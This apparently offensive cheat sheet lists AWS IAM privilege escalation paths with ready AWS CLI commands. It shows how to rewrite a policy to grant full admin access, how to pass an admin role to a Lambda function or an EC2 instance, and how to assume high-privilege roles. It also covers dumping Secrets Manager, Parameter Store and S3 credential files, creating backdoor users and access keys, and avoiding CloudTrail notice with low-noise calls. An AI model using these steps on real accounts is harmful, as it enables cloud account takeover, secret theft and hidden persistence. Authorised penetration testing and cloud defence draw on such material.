# AWS IAM Privilege Escalation Paths in Detail

## Path 1: iam:CreatePolicyVersion
```bash
# Directly grant yourself AdministratorAccess
aws iam create-policy-version \
  --policy-arn <current policy ARN> \
  --policy-document '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}' \
  --set-as-default
```

## Path 2: iam:PassRole + lambda:CreateFunction
```bash
# Create a Lambda function, attach a high-privilege Role → operate inside Lambda using the Role's permissions
aws lambda create-function \
  --function-name pwn \
  --runtime python3.9 \
  --role arn:aws:iam::ACCOUNT:role/AdminRole \
  --handler index.handler \
  --zip-file fileb://pwn.zip
```

## Path 3: iam:PassRole + ec2:RunInstances
```bash
# Launch an EC2 instance, attach a high-privilege Instance Profile
# Then retrieve that Role's credentials via IMDS
```

## Path 4: sts:AssumeRole
```bash
# List Roles that can be assumed
aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument.Statement[?Principal.AWS==`arn:aws:iam::ACCOUNT:user/current-user`]]'

# Assume a high-privilege Role
aws sts assume-role --role-arn arn:aws:iam::ACCOUNT:role/AdminRole --role-session-name pwn
```

## Path 5: Cross-account AssumeRole
Check whether the Trust Policy trusts other accounts. If it trusts `*` or a broad Principal → it can be assumed from any AWS account.

## General Privilege Escalation Approach
1. **Find more credentials**: S3 buckets, Secrets Manager, Parameter Store, Lambda code, EC2 User-Data
2. **Role chain hopping**: current Role → AssumeRole → higher-privilege Role
3. **Create backdoors**: create new users/Access Keys, modify policies, add trust relationships
4. **Service exploitation**: indirectly obtain Role permissions through services such as Lambda/EC2/ECS

## High-Value Data Search
```bash
# Secrets Manager
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id <name>

# Parameter Store
aws ssm get-parameters-by-path --path "/" --recursive --with-decryption

# Sensitive S3 files
aws s3 ls s3://<bucket> --recursive | grep -iE "\.env|backup|password|credential|key|secret"
```

## CloudTrail Stealth
- All API calls are logged by CloudTrail
- **Low noise**: `sts:GetCallerIdentity`, `s3:GetObject`
- **High noise**: `iam:CreateUser`, `iam:AttachPolicy`, `ec2:RunInstances`
- CloudTrail may not be enabled in some regions
- GuardDuty detects anomalous API call patterns
